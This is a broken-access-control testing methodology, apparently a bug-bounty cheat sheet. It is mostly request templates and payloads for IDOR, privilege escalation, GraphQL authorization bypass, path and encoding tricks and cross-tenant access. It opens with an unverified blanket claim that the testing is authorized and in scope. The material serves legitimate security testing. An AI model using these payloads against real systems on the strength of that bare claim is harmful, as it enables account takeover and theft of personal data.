# Broken Access Control — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Numeric IDs** — Sequential/predictable user/object IDs in URLs or parameters
2. **UUID/GUID** — Leaked UUIDs in responses, emails, public endpoints
3. **API Endpoints** — REST/GraphQL endpoints without proper authorization checks
4. **Direct Object References** — File paths, database keys in URLs
5. **Parameter Pollution** — Duplicate parameters with different user IDs
6. **HTTP Method Switching** — Unauthorized access via PUT/PATCH/DELETE when GET is authorized
7. **Forced Browsing** — Admin/internal endpoints accessible without proper role
8. **Horizontal Privilege** — Accessing another user's resources at same privilege level
9. **Vertical Privilege** — Accessing admin/higher-privilege functionality as regular user
10. **Multi-Step Operations** — Authorization checked on step 1 but not step 2+
11. **WebSocket IDOR** — Object IDs in WebSocket messages without auth check
12. **GraphQL IDOR** — Querying other users' data via introspection-discovered fields
13. **Batch/Bulk APIs** — Batch endpoints that bypass per-object auth checks
14. **Export/Download** — Report/file export endpoints with predictable paths
15. **Webhook/Callback** — Manipulating callback IDs or webhook configurations
16. **Mass Assignment** — Sending extra fields (role, is_admin, permissions) in signup/update
17. **Metadata Manipulation** — Changing owner, group, tenant fields in object metadata
18. **Referer/Origin Gating** — Authorization relies on Referer header alone
19. **Feature Flags** — Accessing beta/premium features by toggling hidden flags
20. **Multi-Tenant Leaks** — Cross-tenant data access in SaaS platforms

## Testing Methodology

### Step 1: Set Up Two Accounts
- Create Account A (attacker) and Account B (victim)
- In separate browsers or Burp sessions with different auth tokens
- Document every object ID and resource URL for both accounts
- Capture all cookies, tokens, headers used for authorization

### Step 2: Map All Object References
```
# URL path: /api/users/123/profile, /api/orders/456
# Query params: ?user_id=123&report_id=456
# POST/PUT body: {"userId": 123, "orderId": 456}
# Headers: X-User-Id: 123
# Cookies: user_id=123
# GraphQL variables: {"userId": "abc-def-123"}
```

### Step 3: Swap IDs Between Accounts

**Basic IDOR test:**
```
GET /api/users/VICTIM_ID/profile
Authorization: Bearer ATTACKER_TOKEN
```

**Parameter manipulation:**
```
user_id=VICTIM_ID
userId=VICTIM_ID
uid=VICTIM_ID
id=VICTIM_ID
account_id=VICTIM_ID
owner=VICTIM_ID
author_id=VICTIM_ID
member_id=VICTIM_ID
```

**Array/batch IDOR:**
```json
POST /api/users/bulk
{"ids": [ATTACKER_ID, VICTIM_ID_1, VICTIM_ID_2]}
```

**Wildcard/all query:**
```
GET /api/users?all=true
GET /api/data?scope=global
GET /api/resources?limit=99999
```

### Step 4: Test Privilege Escalation

**Vertical escalation — forced browsing:**
```
GET /admin/dashboard
GET /api/admin/users
POST /api/admin/settings
DELETE /api/admin/users/123
GET /internal/debug
GET /api/staff/reports
GET /management/console
GET /superadmin/
GET /api/v1/admin/config
```

**Role parameter tampering — registration:**
```json
POST /api/register
{"email": "attacker@evil.com", "role": "admin"}
{"email": "attacker@evil.com", "user_type": "staff"}
{"email": "attacker@evil.com", "access_level": 9}
{"email": "attacker@evil.com", "group": "administrators"}
```

**Role parameter tampering — profile update:**
```json
PUT /api/profile
{"name": "test", "is_admin": true}
{"name": "test", "permissions": ["admin", "delete"]}
{"name": "test", "role_id": 1}
{"name": "test", "account_type": "premium"}
```

**Mass assignment — hidden fields:**
```
# Inspect JS source/API schema for field names
# Look for: role, is_admin, is_staff, permissions, access_level,
#   verified, email_verified, account_type, subscription, plan,
#   is_superuser, privilege, clearance, group_id, org_role
# Send them in any user-editable request body
```

**Method-based escalation:**
```
# If GET /resource is allowed, test write methods:
PUT /api/users/VICTIM_ID/profile
PATCH /api/users/VICTIM_ID/email
DELETE /api/users/VICTIM_ID
POST /api/users/VICTIM_ID/reset-password
# Also test OPTIONS to discover allowed methods
OPTIONS /api/admin/users
```

### Step 5: ID Type Manipulation

**Numeric ID prediction:**
```
# If your ID is 1000, try: 999, 1001, 1, 0, -1
# Enumerate ranges: for i in range(1, 10000)
```

**UUID leak hunting:**
```
- API responses listing users/resources
- Invitation/share links
- Email notification sources (X-Mailer headers, unsubscribe links)
- Public profiles/pages
- JavaScript source/config files
- WebSocket messages
- Error messages revealing internal IDs
- Exported CSV/PDF reports
- Browser history (Referer leaks)
- GraphQL introspection
- Mobile API traffic (less sanitized)
- Autocomplete/search suggestions
```

**Encoded ID manipulation:**
```
# Base64: decode, change ID, re-encode
echo "dXNlcl8xMjM=" | base64 -d  # user_123
echo -n "user_456" | base64       # dXNlcl80NTY=

# Hex-encoded IDs
# MD5/SHA hashed IDs — if hash of sequential integer, precompute
# URL-encoded IDs: %31%32%33 = 123
```

**Type juggling:**
```
id=123 vs id="123"
id[]=123
id={"$gt": 0}  (NoSQL injection for IDOR)
id=*  (wildcard)
id=null
id=undefined
```

### Step 6: GraphQL Authorization Bypass

**Direct node query:**
```graphql
query {
  node(id: "VICTIM_GLOBAL_ID") {
    ... on User { email phone address }
    ... on Order { total items { name } }
    ... on Document { content downloadUrl }
  }
}
```

**Nested relationship traversal:**
```graphql
query {
  post(id: "PUBLIC_POST_ID") {
    author {
      email
      privateProfile { ssn dateOfBirth }
      orders { total paymentMethod { last4 } }
    }
  }
}
```

**Field-level authorization bypass:**
```graphql
# Fields protected in one query but not another
query { users { id name } }                    # Allowed
query { users { id name email phone address } } # Also allowed?

# Alias-based bypass
query {
  public: user(id: "me") { name }
  private: user(id: "VICTIM") { email phone }
}
```

**Mutation authorization:**
```graphql
mutation {
  updateUser(id: "VICTIM_ID", input: { role: "ADMIN" }) { id role }
}
mutation {
  deleteProject(id: "VICTIM_PROJECT_ID") { success }
}
mutation {
  transferOwnership(resourceId: "RES_ID", newOwnerId: "ATTACKER_ID") { ok }
}
```

**Batch query abuse:**
```graphql
query {
  user1: user(id: "1") { email }
  user2: user(id: "2") { email }
  user3: user(id: "3") { email }
  # Enumerate up to rate limit
}
```

### Step 7: Multi-Step Authorization Bypass

**Workflow bypass:**
```
# Step 1: Initiate action (auth checked) → get token/ticket
# Step 2: Confirm action (auth NOT checked)
# Attack: use attacker's step-1 token with victim's resource in step 2

POST /api/transfer/init    → {"ticket": "abc123"}
POST /api/transfer/confirm → {"ticket": "abc123", "account_id": "VICTIM_ID"}
```

**State-based bypass:**
```
# Object changes state: draft → pending → approved
# User can edit in "draft" state only
# Attack: edit object directly, skipping state check
PUT /api/document/123 {"content": "changed", "status": "draft"}
```

**Referrer-based gating:**
```
# Admin panel checks Referer: https://target.com/admin
# Attack: set Referer header manually
GET /api/admin/data
Referer: https://target.com/admin/dashboard
```

### Step 8: Path-Based Authorization Bypass

**Path traversal in authorization:**
```
/api/users/ATTACKER_ID/../VICTIM_ID/profile
/api/files/ATTACKER_ID/../../VICTIM_ID/secret.pdf
```

**Case sensitivity bypass:**
```
/api/Users/admin vs /api/users/admin
/Admin vs /admin vs /ADMIN
/admin/ vs /admin vs /admin. vs /admin..;/
/api/ADMIN/users (some frameworks case-insensitive routing)
```

**Null byte / encoding bypass:**
```
/admin%00
/admin%20
/admin%09
/admin%0a
/admin;
/admin..;/
/.;/admin
/admin/./
/admin/../admin/
```

**Version manipulation:**
```
/api/v1/users/profile  (protected)
/api/v2/users/profile  (unprotected — new version, auth not ported)
/api/v0/users/profile  (dev endpoint still live)
/api/internal/users/profile
/api/beta/users/profile
/api/legacy/users/profile
```

**HTTP method override headers:**
```
# Backend checks POST authorization but not PUT:
POST /api/resource HTTP/1.1
X-HTTP-Method-Override: PUT
X-Method-Override: DELETE
X-HTTP-Method: PATCH
```

### Step 9: Multi-Tenant Isolation Testing

**Cross-tenant access:**
```
GET /api/tenant/TENANT_A/resource
Authorization: Bearer TENANT_B_TOKEN

# Subdomain: tenant-a.target.com with tenant-b auth
# Shared resources visible across tenants
```

**Tenant ID manipulation:**
```
# In headers
X-Tenant-Id: VICTIM_TENANT
X-Organization-Id: VICTIM_ORG

# In request body
{"tenant_id": "VICTIM_TENANT", "data": "..."}

# In subdomain
victim-tenant.app.com (use attacker cookies from attacker-tenant.app.com)
```

**Shared resource leaks:**
```
# Resources in shared storage without tenant isolation
GET /uploads/tenant_a/document.pdf  (using tenant_b session)
GET /api/shared/resources?tenant=all
```

### Step 10: Impact Escalation

**IDOR → Account Takeover:**
1. IDOR on password reset / email change / session endpoint / 2FA disable

**IDOR → Data Breach:**
1. Enumerate all user IDs → Extract PII → Access payment info → Download private files

**IDOR → Financial Impact:**
1. Transfer funds from victim → Apply credits to attacker → Modify pricing

**Privilege Escalation → Full Admin:**
1. Mass assignment to gain admin → Access admin panel → Export all user data → Modify billing

**Race Condition IDOR:**
```
1. Start file upload as User A
2. During processing, change owner_id to User B
3. File appears in User B's account
```

## References
- 360+ IDOR/BAC writeups catalogued from bug bounty reports
- Getting all CD keys of any game ($20K Valve)
- Exfiltrate repository data through injected templated service ($11K GitLab)
- Account Takeover via billing ($8K Chaturbate)
- Hacker can bypass 2FA and reporter blacklist through embedded form ($10K HackerOne)
- Pull any Insights/NRQL data from any NR account ($2.5K New Relic)
- IDOR deletes photos and albums from gallery ($1.5K Pornhub)
- Unauthorized access to all collections, products, pages ($2.5K Shopify)
- GitHub import allows user to create child group under existing namespace ($750 GitLab)
